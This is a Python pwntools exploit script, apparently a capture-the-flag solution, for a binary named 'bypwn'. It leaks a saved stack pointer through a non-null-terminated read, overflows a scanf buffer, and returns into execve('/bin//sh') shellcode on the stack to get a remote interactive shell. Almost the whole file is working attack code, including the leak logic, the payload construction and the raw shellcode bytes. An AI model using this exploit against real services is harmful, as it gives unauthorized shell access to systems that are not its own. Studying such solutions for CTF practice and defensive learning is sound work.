#!/usr/bin/env python3
# bypwn exploit: stack overflow (scanf %s) + ret2shellcode (NX off, PIE off)
#
# Vuln: main() does __isoc99_scanf("%s", v4) into v4[72] at rbp-0x50 -> overflow.
# Leak: sub_4007F9() does read(0, s, 0x20) then strdup(s)/printf("%s"); s is not
#       null-terminated so strdup over-reads into the saved rbp -> leaks main_rbp.
# Exploit: retry ASLR until the leaked stack pointer has no whitespace byte
#       (scanf %s stops on whitespace), then overwrite ret addr with shellcode on stack.
from pwn import *

context(arch='amd64', os='linux', log_level='info')

HOST = "CHANGE_ME_HOST"
PORT = 9997

# offset from scanf buffer (rbp-0x50) to return address = 0x58 (88)
RET_OFFSET = 0x58
# shellcode placed right after the return address: main_rbp + 0x10
shellcode = b"\x48\x31\xf6\x56\x48\xbf\x2f\x62\x69\x6e\x2f\x2f\x73\x68\x57\x54\x5f\x6a\x3b\x58\x99\x0f\x05"
WHITESPACE = b" \t\n\x0b\x0c\r"


def build_payload(io):
    io.recvuntil(b'well you input:\n')
    io.send(b'A' * 32)
    io.recvuntil(b'check it, ')
    data = io.recvn(38)                       # 32 'A' + 6 leaked rbp bytes
    io.recvuntil(b'EASY PWN PWN PWN~\n')
    leak = data[32:38]
    main_rbp = u64(leak + b'\x00\x00')
    shellcode_addr = main_rbp + 0x10
    payload = b'A' * RET_OFFSET + p64(shellcode_addr) + shellcode
    if any(c in WHITESPACE for c in p64(shellcode_addr)[:6]):
        return None
    return payload


def main():
    attempt = 0
    while True:
        attempt += 1
        io = remote(HOST, PORT, ssl=True, sni=HOST)
        payload = build_payload(io)
        if payload is None:
            io.close()
            continue
        log.info('attempt=%d payload ready' % attempt)
        io.sendline(payload)
        io.interactive()
        break


if __name__ == '__main__':
    main()
